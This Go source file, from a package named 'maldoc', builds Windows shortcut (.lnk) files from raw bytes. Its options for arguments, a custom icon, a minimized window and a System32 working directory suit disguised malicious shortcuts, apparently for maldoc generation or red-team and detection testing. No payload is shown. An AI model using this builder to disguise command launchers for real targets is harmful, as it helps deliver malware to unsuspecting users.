package maldoc

import (
	"bytes"
	"encoding/binary"
	"unicode/utf16"
)

// buildLnk writes a shortcut as MS-SHLLINK lays it out: a header, a
// LinkInfo with the local path, then the strings (Unicode).
func buildLnk(target, args, icon string, minimized bool) []byte {
	var b bytes.Buffer
	flags := uint32(lnkInfo | lnkUnicode | lnkArgs | lnkWorkDir)
	if icon != "" {
		flags |= lnkIcon
	}
	h := make([]byte, lnkHeaderLen)
	copy(h, lnkMagic)
	binary.LittleEndian.PutUint32(h[0x14:], flags)
	binary.LittleEndian.PutUint32(h[0x18:], 0x20) // archive
	show := uint32(1)
	if minimized {
		show = 7
	}
	binary.LittleEndian.PutUint32(h[0x3C:], show)
	b.Write(h)
	// LinkInfo: header 0x1C, a VolumeID, the base path, an empty suffix
	vol := []byte{0x11, 0, 0, 0, 3, 0, 0, 0, 0x78, 0x56, 0x34, 0x12, 0x10, 0, 0, 0, 0}
	base := append([]byte(target), 0)
	li := make([]byte, 0x1C)
	volOff := 0x1C
	baseOff := volOff + len(vol)
	sufOff := baseOff + len(base)
	size := sufOff + 1
	binary.LittleEndian.PutUint32(li[0:], uint32(size))
	binary.LittleEndian.PutUint32(li[4:], 0x1C)
	binary.LittleEndian.PutUint32(li[8:], 1) // VolumeIDAndLocalBasePath
	binary.LittleEndian.PutUint32(li[0x0C:], uint32(volOff))
	binary.LittleEndian.PutUint32(li[0x10:], uint32(baseOff))
	binary.LittleEndian.PutUint32(li[0x14:], 0)
	binary.LittleEndian.PutUint32(li[0x18:], uint32(sufOff))
	b.Write(li)
	b.Write(vol)
	b.Write(base)
	b.WriteByte(0)
	str := func(s string) {
		u := utf16.Encode([]rune(s))
		binary.Write(&b, binary.LittleEndian, uint16(len(u)))
		binary.Write(&b, binary.LittleEndian, u)
	}
	str(`C:\Windows\System32`)
	str(args)
	if icon != "" {
		str(icon)
	}
	b.Write([]byte{0, 0, 0, 0}) // no extra data
	return b.Bytes()
}
